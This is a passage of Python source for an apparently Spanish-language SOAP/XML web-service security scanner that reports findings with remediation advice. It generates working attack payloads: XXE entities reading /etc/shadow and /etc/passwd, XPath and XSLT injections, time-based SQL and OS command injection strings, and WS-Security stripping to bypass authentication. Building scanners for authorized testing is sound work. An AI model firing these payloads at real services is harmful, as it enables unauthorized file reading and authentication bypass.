    ("file:///etc/shadow", "/etc/shadow (Unix)"),
    ("file:///etc/group", "/etc/group (Unix)"),
    ("file:///etc/hostname", "/etc/hostname (Unix)"),
    ("file:///etc/issue", "/etc/issue (Unix)"),
    ("file:///proc/self/environ", "/proc/self/environ (Unix)"),
    ("file:///c:/windows/win.ini", "win.ini (Windows)"),
    ("file:///c:/windows/system32/drivers/etc/hosts", "hosts (Windows)"),
    ("file:///c:/boot.ini", "boot.ini (Windows)"),
]


def build_xxe_injections(req: ParsedRequest,
                         only_tags: Optional[List[str]] = None) -> List[dict]:
    """
    Construye PoCs de XXE (11 payloads) inyectando en CADA elemento hoja del
    cuerpo XML (acotable con only_tags). Por cada campo:
      - 'canary': entidad DTD interna con un canario; si se refleja, el parser
        expande DTD/entidades => XXE probable (MEDIO).
      - 'file' (x9): entidad externa SYSTEM que lee un archivo del sistema
        (confirmación = contenido del archivo en la respuesta => CRÍTICA).
      - 'xinclude': XInclude (sin DOCTYPE) que lee /etc/passwd; evade servicios
        que bloquean el DOCTYPE pero procesan XInclude (=> CRÍTICA si refleja).
    Total = 11 payloads por campo.
    """
    cases: List[dict] = []
    body_text = req.body.decode("utf-8", "replace") if req.body else ""
    if "<" not in body_text:
        return cases
    decl = re.match(r"\s*<\?xml[^>]*\?>", body_text)
    ins = decl.end() if decl else 0
    only = {t.lower() for t in only_tags} if only_tags else None

    xinc = ('<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" '
            'parse="text" href="file:///etc/passwd"/>')

    for tag_bare, s3, e3, value in _iter_leaves(body_text, only):
        def _doctype(doctype: str, _s3=s3, _e3=e3) -> bytes:
            # Inserta el DOCTYPE tras la declaración y referencia &xxe; en ESTE campo.
            return (body_text[:ins] + doctype + body_text[ins:_s3]
                    + "&xxe;" + body_text[_e3:]).encode("utf-8")

        # 1) Canario (expansión de entidades, sin tocar archivos).
        dt_int = f'<!DOCTYPE foo [ <!ENTITY xxe "{XXE_CANARY}"> ]>'
        cases.append({"desc": f"xxe canario <{tag_bare}>", "variant": "canary",
                      "leak": "", "tag": tag_bare, "method": req.method,
                      "url": req.url, "body": _doctype(dt_int)})
        # 2..10) Entidades externas (lectura de archivo), un objetivo por payload.
        for uri, label in XXE_FILES:
            dt_ext = f'<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "{uri}"> ]>'
            cases.append({"desc": f"xxe <{tag_bare}> {label}", "variant": "file",
                          "leak": label, "tag": tag_bare, "method": req.method,
                          "url": req.url, "body": _doctype(dt_ext)})
        # 11) XInclude (sin DOCTYPE): bypass cuando el DOCTYPE está bloqueado.
        cases.append({"desc": f"xxe XInclude <{tag_bare}>", "variant": "xinclude",
                      "leak": "/etc/passwd (XInclude)", "tag": tag_bare,
                      "method": req.method, "url": req.url,
                      "body": (body_text[:s3] + xinc + body_text[e3:]).encode("utf-8")})
    return cases


def classify_xxe(res: Result, case: dict) -> Tuple[str, List[str], str, str, str]:
    if res.error:
        return "error", [res.error], "", "", ""
    leak = _file_leak_evidence(res.body_text)
    if leak:
        notes = [f"XXE CONFIRMADA: la respuesta contiene {leak}."]
        why = ("EXPLOTABILIDAD DEMOSTRADA: el parser XML resolvió una ENTIDAD EXTERNA "
               "y devolvió el contenido de un archivo del sistema en la respuesta "
               "(XML External Entity / XXE). Permite leer archivos del servidor y, "
               "según el entorno, SSRF o exfiltración. Se clasifica CRÍTICA.")
        return "critical", notes, why, FIX_XXE, leak
    if case.get("variant") == "canary" and XXE_CANARY in (res.body_text or ""):
        notes = ["El parser expandió una entidad DTD interna (canario reflejado)."]
        why = ("La respuesta refleja el valor de una entidad DTD definida por el "
               "atacante: el parser procesa DTD y expande entidades. Aunque no se "
               "leyó un archivo (entidades externas posiblemente bloqueadas), el "
               "procesamiento de DTD habilita XXE y ataques de expansión; requiere "
               "verificación con entidad externa/OOB. Severidad MEDIO.")
        return "medium", notes, why, FIX_XXE, XXE_CANARY
    dtd = _first_match(res.body_text, XML_DTD_SIGNATURES)
    if dtd:
        return "info", [f"El servicio rechazó/limitó el DTD ({dtd}); DOCTYPE no "
                        f"procesado (mitigado)."], "", "", ""
    if _is_soap_fault(res.body_text) or _is_validation_error(res.body_text):
        return "info", ["El payload XXE fue rechazado (SOAP Fault / validación)."], "", "", ""
    return "info", ["Sin evidencia de XXE."], "", "", ""


# --------------------------------------------------------------------------- #
#  2) XPath / XQuery injection (PoC: diferencial booleano + error)
# --------------------------------------------------------------------------- #
FIX_XPATH = ("Parametrizar las consultas XPath/XQuery (variables enlazadas), no "
             "concatenar entrada del usuario; validar y escapar comillas; aplicar "
             "listas blancas de valores esperados.")

# (payload_verdadero, payload_falso) para comparación booleana.
XPATH_BOOL_PAIRS = [
    ("' or '1'='1", "' or '1'='2"),
    ("\" or \"1\"=\"1", "\" or \"1\"=\"2"),
    ("' or 1=1 or '1'='1", "' or 1=2 or '1'='2"),
    ("x' or 'a'='a", "x' or 'a'='b"),
]
XPATH_ERROR_PAYLOADS = ["'", "']", "' or count(/*)=1 or '", "'||'"]


def build_xpath_injections(req: ParsedRequest,
                           only_tags: Optional[List[str]] = None) -> List[dict]:
    """
    Por cada elemento hoja: inyecta pares verdadero/falso (comparación booleana)
    y payloads que provocan error de sintaxis XPath. Conserva el resto del body.
    """
    cases: List[dict] = []
    body_text = req.body.decode("utf-8", "replace") if req.body else ""
    if "<" not in body_text:
        return cases
    only = {t.lower() for t in only_tags} if only_tags else None
    group = 0
    for tag_bare, s3, e3, value in _iter_leaves(body_text, only):
        group += 1

        def repl(newval: str) -> bytes:
            return (body_text[:s3] + newval + body_text[e3:]).encode("utf-8")

        for pi, (tp, fp) in enumerate(XPATH_BOOL_PAIRS):
            cases.append({"tag": tag_bare, "group": group, "pi": pi, "kind": "xp_true",
                          "value": value + tp, "body": repl(value + tp), "method": req.method})
            cases.append({"tag": tag_bare, "group": group, "pi": pi, "kind": "xp_false",
                          "value": value + fp, "body": repl(value + fp), "method": req.method})
        for ei, ep in enumerate(XPATH_ERROR_PAYLOADS):
            cases.append({"tag": tag_bare, "group": group, "pi": 100 + ei, "kind": "xp_err",
                          "value": value + ep, "body": repl(value + ep), "method": req.method})
    return cases


def classify_xpath(tag_bare: str, true_res: Result, false_res: Optional[Result],
                   baseline: Result) -> Tuple[str, List[str], str, str, str]:
    if true_res is None or true_res.error:
        return "error", [true_res.error if true_res else "sin resultado"], "", "", ""
    # 1) Basada en error: firma de motor XPath/XQuery.
    err = _first_match(true_res.body_text, XPATH_ERROR_SIGNATURES)
    if err:
        notes = [f"XPath injection (error) en <{tag_bare}>: motor XPath expuso un error."]
        why = (f"La etiqueta <{tag_bare}> es vulnerable a inyección XPath: el payload "
               f"provocó un error del motor XPath/XQuery ('{err}'), lo que revela que la "
               f"entrada se concatena en una expresión XPath sin sanitizar.")
        return "high", notes, why, FIX_XPATH, err
    if _is_soap_fault(true_res.body_text) or _is_validation_error(true_res.body_text):
        return "info", [f"<{tag_bare}>: payload rechazado (Fault/validación); no es XPath."], "", "", ""
    # 2) Booleana verdadero vs falso.
    if false_res and not false_res.error and not (
            _is_soap_fault(false_res.body_text) or _is_validation_error(false_res.body_text)):
        st_t, st_f = true_res.status or 0, false_res.status or 0
        lt, lf = true_res.length, false_res.length
        ratio = (lt / max(lf, 1)) if (lt and lf) else 1.0
        status_diff = st_t != st_f
        len_diff = ratio > 1.5 or ratio < 0.66
        if status_diff or len_diff:
            det = (f"status {st_t} vs {st_f}" if status_diff else f"tamaño {lt} vs {lf} bytes")
            notes = [f"XPath injection (booleana) en <{tag_bare}>: verdadero difiere de falso ({det})."]
            why = (f"La etiqueta <{tag_bare}> responde distinto a una condición XPath verdadera "
                   f"y a su contraparte falsa ({det}): la condición inyectada altera el "
                   f"resultado de la consulta XPath (inyección booleana).")
            return ("high" if status_diff else "medium"), notes, why, FIX_XPATH, det
    return "info", [f"<{tag_bare}>: sin evidencia de XPath injection."], "", "", ""


# --------------------------------------------------------------------------- #
#  3) SOAPAction spoofing + Content-Type confusion
# --------------------------------------------------------------------------- #
FIX_PROTO = ("Validar que el SOAPAction coincida con la operación del body y "
             "rechazar discrepancias; exigir Content-Type SOAP correcto "
             "(text/xml o application/soap+xml) y rechazar otros; no enrutar por "
             "SOAPAction sin verificar el cuerpo.")


def _hdr_find(headers: Dict[str, str], name: str):
    for k in headers:
        if k.lower() == name.lower():
            return k
    return None


def build_protocol_cases(req: ParsedRequest) -> List[dict]:
    """
    SOAPAction spoofing (vacío, bogus, eliminado) y Content-Type confusion
    (json, texto plano, form-urlencoded, charset erróneo). Mismo body, cabeceras
    alteradas. Clasifica comparando si el servicio sigue 'aceptando' la petición.
    """
    cases: List[dict] = []
    sa_key = _hdr_find(req.headers, "SOAPAction")
    ct_key = _hdr_find(req.headers, "Content-Type")

    def hdr_set(name: str, value) -> Dict[str, str]:
        h = dict(req.headers)
        k = _hdr_find(h, name) or name
        if value is None:
            h.pop(k, None)
        else:
            h[k] = value
        return h

    # SOAPAction spoofing (solo si existe o si el body es SOAP).
    body_text = req.body.decode("utf-8", "replace") if req.body else ""
    if sa_key or "soap" in body_text.lower() or "<" in body_text:
        for label, val in [("SOAPAction vacío", '""'),
                           ("SOAPAction bogus", "http://example.com/NoExisteOp"),
                           ("SOAPAction eliminado", None)]:
            cases.append({"desc": label, "kind": "soapaction", "method": req.method,
                          "url": req.url, "body": req.body, "headers": hdr_set("SOAPAction", val)})
    # Content-Type confusion.
    if ct_key or req.body:
        for label, val in [("Content-Type application/json", "application/json"),
                           ("Content-Type text/plain", "text/plain"),
                           ("Content-Type form-urlencoded", "application/x-www-form-urlencoded"),
                           ("Content-Type charset erróneo", "text/xml; charset=utf-16")]:
            cases.append({"desc": label, "kind": "contenttype", "method": req.method,
                          "url": req.url, "body": req.body, "headers": hdr_set("Content-Type", val)})
    return cases


def classify_protocol(res: Result, baseline: Result, case: dict
                      ) -> Tuple[str, List[str], str, str, str]:
    if res.error:
        return "error", [res.error], "", "", ""
    if not _request_accepted(baseline):
        return "info", ["La baseline no fue aceptada; no se puede comparar."], "", "", ""
    if not _request_accepted(res):
        return "info", [f"'{case['desc']}' fue rechazada (Fault/4xx); validación correcta."], "", "", ""
    # La petición manipulada fue ACEPTADA => debilidad de validación/enforcement.
    kind = case["kind"]
    diff = (res.status != baseline.status) or (
        baseline.length and res.length and
        (res.length / max(baseline.length, 1) > 1.5 or res.length / max(baseline.length, 1) < 0.66))
    if kind == "soapaction":
        if diff:
            why = (f"El gateway aceptó la petición con '{case['desc']}' y respondió DISTINTO "
                   f"a la baseline (status/tamaño), señal de que el enrutamiento depende del "
                   f"SOAPAction y puede invocarse/omitirse una operación manipulando la "
                   f"cabecera (SOAPAction spoofing).")
            return "high", [f"SOAPAction spoofing: aceptado y con respuesta distinta ({case['desc']})."], why, FIX_PROTO, f"status {res.status}"
        why = (f"El servicio procesó la petición con '{case['desc']}' igual que la baseline: "
               f"no valida que el SOAPAction corresponda a la operación del cuerpo.")
        return "medium", [f"SOAPAction no validado ({case['desc']})."], why, FIX_PROTO, f"status {res.status}"
    else:  # contenttype
        why = (f"El servicio procesó el cuerpo SOAP/XML con '{case['desc']}': no valida el "
               f"Content-Type, lo que facilita confusión de parsers y evasión de controles "
               f"que dependen del tipo declarado.")
        return "medium", [f"Content-Type no validado ({case['desc']})."], why, FIX_PROTO, f"status {res.status}"


# --------------------------------------------------------------------------- #
#  4) Manipulación estructural / validación XSD
# --------------------------------------------------------------------------- #
FIX_STRUCT = ("Validar SIEMPRE contra el XSD en el borde (DataPower 'Validate' / "
              "Spring-WS PayloadValidatingInterceptor) rechazando elementos "
              "faltantes, duplicados, extra o con namespace incorrecto; no delegar "
              "la validación al backend.")


def build_structural_cases(req: ParsedRequest) -> List[dict]:
    """
    Rompe la estructura del XML para medir cuán estricta es la validación:
      - quitar el primer elemento obligatorio,
      - duplicar el primer elemento,
      - cambiar el prefijo de namespace (sin declararlo),
      - insertar un elemento extra no declarado.
    """
    cases: List[dict] = []
    body_text = req.body.decode("utf-8", "replace") if req.body else ""
    m = _first_leaf(body_text)
    if not m:
        return cases
    full = m.group(0)              # <tag>valor</tag>
    open_t, val, close_t = m.group(1), m.group(3), m.group(4)
    tag_bare = m.group(2)
    s0, e0 = m.start(0), m.end(0)

    def rebuild(new_fragment: str) -> bytes:
        return (body_text[:s0] + new_fragment + body_text[e0:]).encode("utf-8")

    cases.append({"desc": f"quitar obligatorio <{tag_bare}>", "mutation": "quitar",
                  "method": req.method, "url": req.url, "body": rebuild("")})
    cases.append({"desc": f"duplicar <{tag_bare}>", "mutation": "duplicar",
                  "method": req.method, "url": req.url, "body": rebuild(full + full)})
    # Namespace/prefijo: si tiene prefijo lo cambia; si no, le añade uno no declarado.
    if ":" in tag_bare:
        mutated = open_t.replace(tag_bare, "zz:" + tag_bare.split(":")[-1], 1) + val + \
                  close_t.replace(tag_bare, "zz:" + tag_bare.split(":")[-1], 1)
    else:
        mutated = open_t.replace("<" + tag_bare, "<zz:" + tag_bare, 1) + val + \
                  close_t.replace("</" + tag_bare, "</zz:" + tag_bare, 1)
    cases.append({"desc": f"namespace/prefijo inválido en <{tag_bare}>", "mutation": "namespace",
                  "method": req.method, "url": req.url, "body": rebuild(mutated)})
    cases.append({"desc": "elemento extra no declarado <zzExtra>", "mutation": "extra",
                  "method": req.method, "url": req.url,
                  "body": rebuild("<zzExtra>PoC</zzExtra>" + full)})
    return cases


def classify_structural(res: Result, baseline: Result, case: dict
                        ) -> Tuple[str, List[str], str, str, str]:
    if res.error:
        return "error", [res.error], "", "", ""
    if not _request_accepted(baseline):
        return "info", ["La baseline no fue aceptada; no se puede comparar."], "", "", ""
    if _request_accepted(res):
        mut = case["mutation"]
        why = (f"El servicio ACEPTÓ (status {res.status}, sin Fault ni validación) una "
               f"petición con la estructura alterada ('{case['desc']}'). La validación de "
               f"esquema XSD es débil o no se aplica en el borde: un elemento "
               f"{'faltante' if mut=='quitar' else 'duplicado/extra/mal-namespaced'} debería "
               f"rechazarse. Habilita evasión de validación y entrada inesperada al backend.")
        return "medium", [f"Validación XSD débil: aceptó '{case['desc']}'."], why, FIX_STRUCT, f"status {res.status}"
    return "info", [f"'{case['desc']}' fue rechazada (validación correcta)."], "", "", ""


# --------------------------------------------------------------------------- #
#  5) WS-Security (enforcement de seguridad SOAP)
# --------------------------------------------------------------------------- #
FIX_WSSEC = ("Exigir y VERIFICAR el encabezado WS-Security en el gateway: validar "
             "firma, vigencia del Timestamp (ventana corta), nonce anti-replay y "
             "credenciales; rechazar mensajes sin seguridad o con token inválido "
             "ANTES de enrutar al backend.")


def _has_wssecurity(body_text: str) -> bool:
    return bool(re.search(
        r"(?i)<(?:\w+:)?Security\b|UsernameToken|<(?:\w+:)?Timestamp\b|"
        r"<(?:\w+:)?Signature\b|wsse|oasis-200401-wss", body_text or ""))


def build_wssec_cases(req: ParsedRequest) -> List[dict]:
    """
    Mutaciones de WS-Security para medir el enforcement:
      - eliminar todo el encabezado <Security>,
      - caducar el Timestamp (Expires en el pasado),
      - alterar Password/Nonce (credencial inválida),
      - eliminar la firma <Signature>.
    Solo aplica si la petición trae WS-Security.
    """
    cases: List[dict] = []
    body_text = req.body.decode("utf-8", "replace") if req.body else ""
    if not _has_wssecurity(body_text):
        return cases

    def mk(desc, mutation, new_body):
        cases.append({"desc": desc, "mutation": mutation, "method": req.method,
                      "url": req.url, "body": new_body.encode("utf-8")})

    # a) eliminar el encabezado Security completo.
    nb, n = re.subn(r"<(\w+:)?Security\b.*?</(\w+:)?Security\s*>", "", body_text,
                    flags=re.IGNORECASE | re.DOTALL)
    if n:
        mk("WS-Security eliminado", "sin-seguridad", nb)
    # b) caducar Timestamp (Created y Expires en el pasado).
    nb2 = re.sub(r"(<(?:\w+:)?Created[^>]*>)[^<]*(</)", r"\g<1>2000-01-01T00:00:00Z\g<2>",
                 body_text, flags=re.IGNORECASE)
    nb2b, n2 = re.subn(r"(<(?:\w+:)?Expires[^>]*>)[^<]*(</)", r"\g<1>2000-01-01T00:00:01Z\g<2>",
                       nb2, flags=re.IGNORECASE)
    if n2:
        mk("Timestamp caducado (Expires en el pasado)", "timestamp-expirado", nb2b)
    # c) alterar Password y Nonce.
    nb3, n3 = re.subn(r"(<(?:\w+:)?Password[^>]*>)[^<]*(</)", r"\g<1>WRONGPASS_PoC\g<2>",
                      body_text, flags=re.IGNORECASE)
    nb3 = re.sub(r"(<(?:\w+:)?Nonce[^>]*>)[^<]*(</)", r"\g<1>QUJDRA==\g<2>", nb3, flags=re.IGNORECASE)
    if n3:
        mk("Credencial inválida (Password/Nonce alterados)", "credencial-invalida", nb3)
    # d) eliminar la firma digital.
    nb4, n4 = re.subn(r"<(\w+:)?Signature\b.*?</(\w+:)?Signature\s*>", "", body_text,
                      flags=re.IGNORECASE | re.DOTALL)
    if n4:
        mk("Firma digital eliminada", "sin-firma", nb4)
    return cases


def classify_wssec(res: Result, baseline: Result, case: dict
                   ) -> Tuple[str, List[str], str, str, str]:
    if res.error:
        return "error", [res.error], "", "", ""
    if not _request_accepted(baseline):
        return "info", ["La baseline no fue aceptada; no se puede comparar."], "", "", ""
    if _request_accepted(res):
        why = (f"El servicio PROCESÓ (status {res.status}, sin Fault de seguridad) un mensaje "
               f"con '{case['desc']}'. La seguridad WS-Security no se está verificando en el "
               f"borde: permite bypass de autenticación/integridad (mensaje sin token, token "
               f"caducado, credencial inválida o sin firma es aceptado).")
        return "high", [f"WS-Security no verificado: aceptó '{case['desc']}'."], why, FIX_WSSEC, f"status {res.status}"
    return "info", [f"'{case['desc']}' fue rechazada (seguridad verificada)."], "", "", ""


# --------------------------------------------------------------------------- #
#  6a) XSLT injection
# --------------------------------------------------------------------------- #
FIX_XSLT = ("No incrustar entrada del usuario en stylesheets XSLT; deshabilitar "
            "funciones de extensión y acceso a archivos/red en el procesador "
            "(secure processing); validar/escapar la entrada antes de transformar.")

# Payloads: AVT {expr}, elemento xsl embebido, y disparadores de error.
XSLT_PAYLOADS = [
    "{system-property('xsl:vendor')}",
    "<xsl:value-of select=\"system-property('xsl:vendor')\"/>",
    "{system-property('xsl:version')}",
    "{1 div 0}",
]


def build_xslt_injections(req: ParsedRequest,
                          only_tags: Optional[List[str]] = None) -> List[dict]:
    """Inyecta payloads XSLT en el valor de cada elemento hoja."""
    cases: List[dict] = []
    body_text = req.body.decode("utf-8", "replace") if req.body else ""
    if "<" not in body_text:
        return cases
    only = {t.lower() for t in only_tags} if only_tags else None
    for tag_bare, s3, e3, value in _iter_leaves(body_text, only):
        for pi, p in enumerate(XSLT_PAYLOADS):
            nb = (body_text[:s3] + value + p + body_text[e3:]).encode("utf-8")
            cases.append({"tag": tag_bare, "pi": pi, "value": p,
                          "desc": f"xslt <{tag_bare}> {p[:28]}",
                          "method": req.method, "url": req.url, "body": nb})
    return cases


def classify_xslt(tag_bare: str, res: Result) -> Tuple[str, List[str], str, str, str]:
    if res.error:
        return "error", [res.error], "", "", ""
    vendor = _first_match(res.body_text, XSLT_VENDOR_SIGNATURES)
    if vendor:
        notes = [f"XSLT injection en <{tag_bare}>: se ejecutó una función XSLT (vendor reflejado)."]
        why = (f"La respuesta refleja la salida de una función XSLT (system-property => "
               f"'{vendor}'): la entrada de <{tag_bare}> llega a una transformación XSLT y "
               f"se evalúa como código XSLT. Permite ejecutar funciones del procesador y, "
               f"según extensiones habilitadas, lectura de archivos/SSRF.")
        return "high", notes, why, FIX_XSLT, vendor
    err = _first_match(res.body_text, XSLT_ERROR_SIGNATURES)
    if err:
        notes = [f"<{tag_bare}>: error de procesador XSLT divulgado ({err})."]
        why = (f"El payload provocó un error del motor XSLT ('{err}'), lo que indica que la "
               f"entrada alcanza una transformación XSLT (inyección probable) y divulga el "
               f"motor usado. Requiere verificación manual de ejecución.")
        return "medium", notes, why, FIX_XSLT, err
    if _is_soap_fault(res.body_text) or _is_validation_error(res.body_text):
        return "info", [f"<{tag_bare}>: payload XSLT rechazado (Fault/validación)."], "", "", ""
    return "info", [f"<{tag_bare}>: sin evidencia de XSLT injection."], "", "", ""


# --------------------------------------------------------------------------- #
#  6b) Inyección ciega basada en tiempo (SQLi / cmdi)
# --------------------------------------------------------------------------- #
FIX_TIMEBASED = ("Parametrizar consultas y no pasar entrada a intérpretes; aplicar "
                 "timeouts y límites; la latencia controlada confirma inyección a "
                 "ciegas aunque no haya salida en la respuesta.")

# Plantillas de retardo por motor; {D} = segundos de retardo.
TIMEBASED_PAYLOADS = [
    ("MySQL", "' OR SLEEP({D})-- -"),
    ("MySQL", "'||SLEEP({D})||'"),
    ("MSSQL", "';WAITFOR DELAY '0:0:{D}'--"),
    ("PostgreSQL", "';SELECT pg_sleep({D})--"),
    ("Oracle", "' OR DBMS_PIPE.RECEIVE_MESSAGE('a',{D})=1--"),
    ("OS", ";sleep {D}"),
    ("OS", "`sleep {D}`"),
    ("OS", "|sleep {D}"),
]


def build_timebased_cases(req: ParsedRequest, delay: int,
                          only_tags: Optional[List[str]] = None) -> List[dict]:
    """
    Inyecta un retardo (sleep) en el PRIMER elemento hoja (o campo query/body)
    para confirmar inyección a ciegas por diferencia de tiempo. Cada caso trae
    su payload de control (sin retardo) para medir el delta.
    """
    cases: List[dict] = []
    body_text = req.body.decode("utf-8", "replace") if req.body else ""
    only = {t.lower() for t in only_tags} if only_tags else None
    leaves = _iter_leaves(body_text, only, limit=5) if "<" in body_text else []
    for tag_bare, s3, e3, value in leaves:
        for engine, tpl in TIMEBASED_PAYLOADS:
            payload = tpl.replace("{D}", str(delay))
            body_sleep = (body_text[:s3] + value + payload + body_text[e3:]).encode("utf-8")
            # Control: mismo punto, retardo 0 (sin espera).
            ctrl = tpl.replace("{D}", "0")
            body_ctrl = (body_text[:s3] + value + ctrl + body_text[e3:]).encode("utf-8")
            cases.append({"tag": tag_bare, "engine": engine, "value": payload,
                          "method": req.method, "url": req.url,
                          "body": body_sleep, "body_ctrl": body_ctrl})
    return cases


# --------------------------------------------------------------------------- #
#  Impresión de hallazgos
# --------------------------------------------------------------------------- #
# Esquema de colores: Crítico=Rojo, Alto=Naranja, Medio=Amarillo,
# Bajo=Verde, Informativa=Blanca.
LEVEL_FMT = {
    "critical": lambda s: C.red(C.bold(s)),
    "high":   lambda s: C.orange(s),
    "medium": lambda s: C.yellow(s),
    "low":    lambda s: C.green(s),
    "info":   lambda s: C.white(s),
    "error":  lambda s: C.gray(s),
}
LEVEL_TAG = {
    "critical": "CRÍTICA", "high": "ALTO", "medium": "MEDIO", "low": "BAJO",
    "info": "info", "error": "err ",
}


def tag(level: str) -> str:
    return LEVEL_FMT.get(level, str)(f"[{LEVEL_TAG.get(level, level)}]")


# --------------------------------------------------------------------------- #
#  Flujo principal
# --------------------------------------------------------------------------- #
def run(req: ParsedRequest, methods: List[str], timeout: float,
        delay: float, do_methods: bool, do_traversal: bool,
        proxy: Optional[str] = None,
        traversal_payloads: Optional[List[str]] = None,
        threads: int = 1, interval_s: float = 0.0,
        target_name: str = "target",
        elog: Optional["ExecLog"] = None,
        progress: Optional["Progress"] = None,
        do_cmdi: bool = False,
        cmdi_commands: Optional[List[str]] = None,
        show_low: bool = False,
        do_tags: bool = False,
        tags_only: Optional[List[str]] = None,
        sqli_payloads: Optional[List[str]] = None,
        type_payloads: Optional[List[str]] = None,
        do_xxe: bool = False,
        do_xpath: bool = False,
        do_proto: bool = False,
        do_struct: bool = False,
        do_wssec: bool = False,
        do_xslt: bool = False,
        do_timebased: bool = False,
        time_delay: int = 5,
        catalog: Optional[Dict[str, Tuple[str, str]]] = None) -> dict:
    """
    Evalúa un microservicio. Devuelve un dict con los contadores de hallazgos,
    la cantidad de payloads lanzados y el detalle de hallazgos para el informe.
    Los hallazgos de severidad BAJA no se imprimen en terminal (salvo show_low),
    pero sí se registran en el log y el detalle del informe.
    """
    if proxy:
        print(C.gray(f"[*] Tráfico enrutado por proxy: {proxy}"))
    if threads > 1 or interval_s:
        print(C.gray(f"[*] Concurrencia: {threads} hilo(s) por lote, "
                     f"{int(interval_s * 1000)} ms entre lotes"))

    summary_counts = {"critical": 0, "high": 0, "medium": 0, "low": 0}
    launched = 0  # payloads/peticiones lanzadas contra este objetivo
    phase_sent: Dict[str, int] = {}  # pruebas enviadas por fase (para el resumen)
    findings: List[dict] = []  # detalle para el informe CSV/JSON

    def bump(level: str):
        if level in summary_counts:
            summary_counts[level] += 1

    def seqn(tipo: str, res: Result, level: str) -> int:
        """Numera la ejecución y la registra en el log. Devuelve el #seq."""
        if elog:
            return elog.record(target_name, tipo, res, level)
        return 0

    cat = catalog or DEFAULT_CATALOG

    def rec_finding(seq, phase, level, res, summary, why="", fix="", evidence=""):
        """Guarda el hallazgo para el informe CSV/JSON."""
        nombre, est_ids = catalog_entry(cat, phase, summary)
        findings.append({
            "seq": seq, "target": target_name, "phase": phase, "level": level,
            "severidad": LEVEL_TAG.get(level, level).strip(),
            "nombre": nombre, "dominio": domain_label(est_ids),
            "estandar": lineamiento_text(est_ids),
            "method": res.method, "status": res.status,
            "payload": res.payload, "summary": summary,
            "justificacion": why, "remediacion": fix, "evidencia": evidence,
            "respuesta": _resp_snippet(res),
            "url": res.url, "fecha": res.ts,
        })

    def show_finding(why: str, fix: str):
        """Imprime justificación y remediación (solo Crítica/Alto/Medio)."""
        if why:
            print(C.gray("             Justificación: ") + why)
        if fix:
            print(C.green("             Remediación : ") + fix)

    print(C.bold("\n=== Petición parseada ==="))
    print(req.summary())

    # Baseline con el método original (secuencial: sirve de referencia para todo)
    baseline = send(get_session(proxy), req.method, req.url, req.headers,
                    req.body, req.verify_tls, timeout, "baseline",
                    payload=f"{req.method} {req.url}", keep_body=True)
    launched += 1
    bseq = seqn("baseline", baseline, "info")

    # ---- Higiene de cabeceras sobre la respuesta base ----
    if baseline.error:
        print(C.red(f"\n[!] [#{bseq:05d}] La petición base falló: {baseline.error}"))
    else:
        print(C.bold("\n=== Higiene de cabeceras (respuesta base) ==="))
        print(f"  [#{bseq:05d}] Base: {req.method} -> {baseline.status} {baseline.reason} "
              f"({baseline.length} bytes, {baseline.elapsed_ms} ms)")
        hyg = header_hygiene(baseline)
        phase_sent["header"] = len(SECURITY_HEADERS) + len(DISCLOSURE_HEADERS) + 1
        if not hyg:
            print(C.green("  Sin observaciones de cabeceras."))
        for level, msg, why, fix in hyg:
            bump(level)
            hseq = seqn("header", baseline, level)   # siempre al log
            rec_finding(hseq, "header", level, baseline, msg, why, fix)
            if level == "low" and not show_low:
                continue  # BAJA: no se imprime en terminal (sí queda en log/informe)
            print(f"  [#{hseq:05d}] {tag(level)} {msg}")
            if level in ("critical", "high", "medium"):
                show_finding(why, fix)

    # ---- Fuzzing de métodos (concurrente) ----
    if do_methods:
        print(C.bold("\n=== Fuzzing de métodos HTTP ==="))

        # CONNECT a través de un proxy no llega al servidor: el proxy (p. ej. Burp)
        # responde él mismo "200 Connection established" para abrir un túnel, lo que
        # produciría un falso positivo. Si hay proxy, se omite CONNECT.
        run_methods = methods
        if proxy and "CONNECT" in methods:
            run_methods = [m for m in methods if m != "CONNECT"]
            print(C.yellow("  [i] CONNECT omitido: con proxy activo lo responde el "
                           "propio proxy (no el servidor). Para probarlo, lánzalo sin proxy."))
            if elog:
                skip_res = Result("method:CONNECT", "CONNECT", req.url, None, "",
                                  CaseInsensitiveDict(), 0, 0,
                                  error="omitido (proxy intercepta CONNECT)",
                                  ts=datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3],
                                  payload=f"CONNECT {req.url}")
                sseq = elog.record(target_name, "method-skip", skip_res, "info")
                print(C.gray(f"  #{sseq:05d} CONNECT  SKIP (proxy)"))

        def method_worker(m):
            return send(get_session(proxy), m, req.url, req.headers, req.body,
                        req.verify_tls, timeout, f"method:{m}",
                        payload=f"{m} {req.url}", keep_body=True)

        prog_cb = (lambda d, t: progress.update(d, t, "métodos ")) if progress else None
        results = execute_concurrent(run_methods, method_worker, threads, interval_s,
                                     on_done=prog_cb, key_fn=lambda m: m)
        if progress:
            progress.done()
        launched += len(run_methods)
        phase_sent["method"] = len(run_methods)
        methods = run_methods

        print(C.gray(f"  {'SEQ':>7} {'MÉTODO':8} {'STATUS':6} {'LEN':>8} {'ms':>6}  nivel"))
        for m, res in zip(methods, results):
            level, notes, why, fix = classify_method(res)
            if level in ("critical", "high", "medium", "low"):
                bump(level)
            mseq = seqn("method", res, level)      # siempre al log
            if level in ("critical", "high", "medium", "low"):
                rec_finding(mseq, "method", level, res, "; ".join(notes), why, fix)
            if level == "low" and not show_low:
                continue  # BAJA: no se imprime en terminal
            status_s = str(res.status) if res.status else "ERR"
            lvl_s = tag(level) if level != "info" else ""
            print(f"  #{mseq:05d} {m:8} {status_s:6} {res.length:>8} "
                  f"{res.elapsed_ms:>6}  {lvl_s}")
            for nt in notes:
                col = LEVEL_FMT.get(level, str) if level in ("critical", "high", "medium", "low") else C.gray
                print(col(f"             > {nt}"))
            if level in ("critical", "high", "medium"):
                show_finding(why, fix)

    # ---- Path traversal (concurrente) ----
    if do_traversal:
        print(C.bold("\n=== Path traversal (análisis por status + cabeceras) ==="))
        if baseline.error:
            print(C.gray("  Omitido: la baseline falló, no hay referencia para comparar."))
        else:
            payloads = traversal_payloads or DEFAULT_TRAVERSAL_PAYLOADS
            trav_urls = build_traversal_urls(req.url, payloads)
            # Se conservan el método y el body originales de la petición,
            # para no alterar la semántica del servicio (p. ej. SOAP con POST).
            trav_method = req.method

            # Control baseline: una ruta inexistente (no resuelve a archivo),
            # para ratificar cada respuesta. Si el payload responde igual que
            # este control o que la baseline válida, NO es hallazgo.
            ctrl_payload = f"zz_noexiste_{os.urandom(4).hex()}"
            ctrl_url = build_traversal_urls(req.url, [ctrl_payload])[0][1]
